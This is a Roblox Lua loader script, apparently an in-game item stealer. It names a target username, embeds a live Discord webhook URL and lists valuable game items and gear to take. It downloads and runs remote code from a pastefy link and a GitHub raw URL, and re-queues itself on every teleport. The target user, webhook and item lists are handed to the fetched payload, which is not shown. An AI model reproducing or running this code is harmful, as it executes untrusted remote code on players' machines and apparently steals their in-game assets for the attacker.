local TARGET_USER = "dalbaeb2286662"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1551993828096090184/euDI6jUBdXd8P2F2mUlyiTiuNbBoATHrb2YxGSy5RXHFenCuDSSuAZzuACLlDFiAe_Cd"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Garama and Madundung"] = true,
    ["Gold and Diamond"] = true,
    ["Capitano Americano"] = true,
    ["Capitano Moby"] = true,
    ["Chimnino"] = true,
    ["Fragola La La La"] = true,
    ["Gold Gold Gold"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Kepat"] = true,
    ["Ketupat Bros"] = true,
    ["Los Dragons"] = true,
    ["W or L"] = true,
    ["La Ginger Sekolah"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Burguro and Fryuro"] = true,
    ["Hydra Serpent"] = true,
    ["S'more Serat"] = true,
    ["La Craft Machine"] = true,
    ["Money Money Bros"] = true,
    ["Steakini Fattini"] = true,
    ["Sammyni Cakini"] = true,
    ["Centrucci Nuclucci"] = true,
    ["John Doe"] = true,
    ["Rhino Helicopterino"] = true,
    ["Caylusaurus"] = true,
    ["Los Hackers"] = true,
    ["Jelly Moby"] = true,
    ["Bearito Cabinito"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["Los Tangcitos"] = true,
    ["Los Tictacs"] = true,
    ["Celestial Pegasus"] = true,
    ["Cash or Card"] = true,
    ["Celularcini Viciosini"] = true,
    ["Chillin Chili"] = true,
    ["Chipso and Queso"] = true,
    ["Cooki and Milki"] = true
}

local TargetBaseSkins = {
    
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Demon's Head"] = true,
    ["Radioactive Airstrike"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Santa's Sleigh"] = true,
    ["Rainbow Slap"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Cursed Slap"] = true,
    ["Yin Yang Slap"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)